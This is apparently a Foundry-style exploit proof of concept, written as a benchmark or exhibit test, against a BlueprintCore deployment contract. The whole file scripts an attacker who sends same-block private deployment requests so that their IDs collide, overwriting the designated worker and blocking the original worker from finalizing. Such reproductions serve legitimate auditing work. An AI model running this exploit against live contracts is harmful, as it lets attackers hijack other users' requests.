// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        // relies on two transactions landing in the same block (same block.timestamp)
        _impact("cond_specific_timing", 1);

        address attacker = vm.addr(0xBAD);
        address workerA = address(0x1111);
        address workerB = address(0x2222);
        string memory proposal = "cHJvcG9zYWwtYmFzZTY0LWRhdGE=";
        string memory urlA = "https://worker-a.crestal.network";
        string memory urlB = "https://worker-b.crestal.network";
        bytes32 projA = bytes32(uint256(0x1111));
        bytes32 projB = bytes32(uint256(0x2222));

        // ---- first private deployment request (same block for everything below) ----
        vm.startPrank(attacker);
        bytes32 rid1 = blueprint.createProjectIDAndPrivateDeploymentRequest(projA, proposal, workerA, urlA);
        vm.stopPrank();

        (BlueprintCore.Status st1, address w1) = blueprint.requestDeploymentStatus(rid1);
        assertEq(uint8(st1), uint8(BlueprintCore.Status.Pickup), "first request not in Pickup status");
        assertEq(w1, workerA, "first request not assigned to workerA");

        // ---- Attempt 1 (hypothesis literal): same projectId, different privateWorkerAddress/serverURL ----
        bool secondCallOk = false;
        bytes32 rid2;
        vm.startPrank(attacker);
        try blueprint.createProjectIDAndPrivateDeploymentRequest(projA, proposal, workerB, urlB) returns (bytes32 r) {
            secondCallOk = true;
            rid2 = r;
        } catch {}
        vm.stopPrank();

        bool collided = secondCallOk && (rid2 == rid1);

        // ---- Attempt 2 (fallback): fresh projectId, same user/proposal/block, different worker/serverURL ----
        if (!collided) {
            vm.startPrank(attacker);
            bytes32 rid3 = blueprint.createProjectIDAndPrivateDeploymentRequest(projB, proposal, workerB, urlB);
            vm.stopPrank();
            collided = (rid3 == rid1);
        }

        // ---- assert harmful outcome: colliding requestID overwrote the first private request ----
        assertTrue(collided, "private deployment requestIDs are unique - no collision/overwrite possible");

        (, address wAfter) = blueprint.requestDeploymentStatus(rid1);
        assertEq(wAfter, workerB, "first request's designated worker was not overwritten by second request");

        // ---- workerA (the originally designated worker) can no longer finalize request 1 ----
        bool workerACanFinalize = false;
        vm.startPrank(workerA);
        try blueprint.submitProofOfDeployment(projA, rid1, "cHJvb2Y=") {
            workerACanFinalize = true;
        } catch {}
        vm.stopPrank();
        assertFalse(workerACanFinalize, "workerA can still finalize the hijacked request");
    }
}
